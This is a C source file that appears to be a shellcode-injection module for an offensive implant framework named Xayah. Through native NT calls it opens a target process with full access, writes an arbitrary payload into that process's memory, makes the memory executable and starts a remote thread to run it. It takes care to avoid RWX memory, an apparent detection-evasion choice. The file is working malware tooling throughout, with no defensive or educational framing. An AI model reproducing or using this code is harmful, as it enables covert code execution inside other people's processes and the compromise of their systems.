/*
 * Inject technique PIC for Xayah shellcode-load.
 * ABI: InjectEntry(XINJECT_API*, pid, x64, payload, size, offset, argv, argc, flags)
 * Never uses RWX.
 */

#include <InjectTech.h>

#define SEC(s) __attribute__((section(".text$" #s)))

SEC(B) DWORD InjectEntry(
    XINJECT_API *Api,
    DWORD Pid,
    BOOL x64,
    PVOID Payload,
    SIZE_T Size,
    UINT64 Offset,
    PVOID Argv,
    SIZE_T Argc,
    DWORD Flags
) {
    HANDLE Process = NULL;
    HANDLE Thread = NULL;
    CLIENT_ID Client = { 0 };
    OBJECT_ATTRIBUTES ObjAttr = { 0 };
    NTSTATUS NtStatus;
    DWORD Status = 0;
    PVOID Memory = NULL;
    SIZE_T Region = Size;
    SIZE_T Written = 0;
    ULONG OldProt = 0;
    PVOID ProtBase;
    SIZE_T ProtSize;

    (void)x64;
    (void)Argv;
    (void)Argc;
    (void)Flags;

    if (!Api || !Payload || Size == 0 || Offset >= Size)
        return 1;

    InitializeObjectAttributes(&ObjAttr, NULL, 0, NULL, NULL);
    Client.UniqueProcess = (HANDLE)(ULONG_PTR)Pid;
    Client.UniqueThread = NULL;

    NtStatus = Api->NtOpenProcess(&Process, PROCESS_ALL_ACCESS, &ObjAttr, &Client);
    if (!NT_SUCCESS(NtStatus)) {
        if (Api->TransmitPrintf)
            Api->TransmitPrintf(XAYAH_CB_ERROR, "tech-inject: open failed", 24);
        return 1;
    }

    NtStatus = Api->NtAllocateVirtualMemory(
        Process, &Memory, 0, &Region, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!NT_SUCCESS(NtStatus) || !Memory) {
        if (Api->TransmitPrintf)
            Api->TransmitPrintf(XAYAH_CB_ERROR, "tech-inject: alloc failed", 25);
        Status = 1;
        goto DONE;
    }

    Written = Size;
    NtStatus = Api->NtWriteVirtualMemory(Process, Memory, Payload, Size, &Written);
    if (!NT_SUCCESS(NtStatus)) {
        if (Api->TransmitPrintf)
            Api->TransmitPrintf(XAYAH_CB_ERROR, "tech-inject: write failed", 25);
        Status = 1;
        goto DONE;
    }

    ProtBase = Memory;
    ProtSize = Size;
    NtStatus = Api->NtProtectVirtualMemory(
        Process, &ProtBase, &ProtSize, PAGE_EXECUTE_READ, &OldProt);
    if (!NT_SUCCESS(NtStatus)) {
        if (Api->TransmitPrintf)
            Api->TransmitPrintf(XAYAH_CB_ERROR, "tech-inject: protect failed", 27);
        Status = 1;
        goto DONE;
    }

    NtStatus = Api->NtCreateThreadEx(
        &Thread, THREAD_ALL_ACCESS, NULL, Process,
        (PVOID)((unsigned char *)Memory + (SIZE_T)Offset),
        NULL, 0, 0, 0, 0, NULL);
    if (!NT_SUCCESS(NtStatus)) {
        if (Api->TransmitPrintf)
            Api->TransmitPrintf(XAYAH_CB_ERROR, "tech-inject: thread failed", 26);
        Status = 1;
        goto DONE;
    }

    if (Api->TransmitPrintf)
        Api->TransmitPrintf(XAYAH_CB_GOOD, "tech-inject: started", 20);

DONE:
    if (Status && Memory) {
        SIZE_T Zero = 0;
        Api->NtFreeVirtualMemory(Process, &Memory, &Zero, MEM_RELEASE);
    }
    if (Thread)
        Api->NtClose(Thread);
    if (Process)
        Api->NtClose(Process);
    return Status;
}
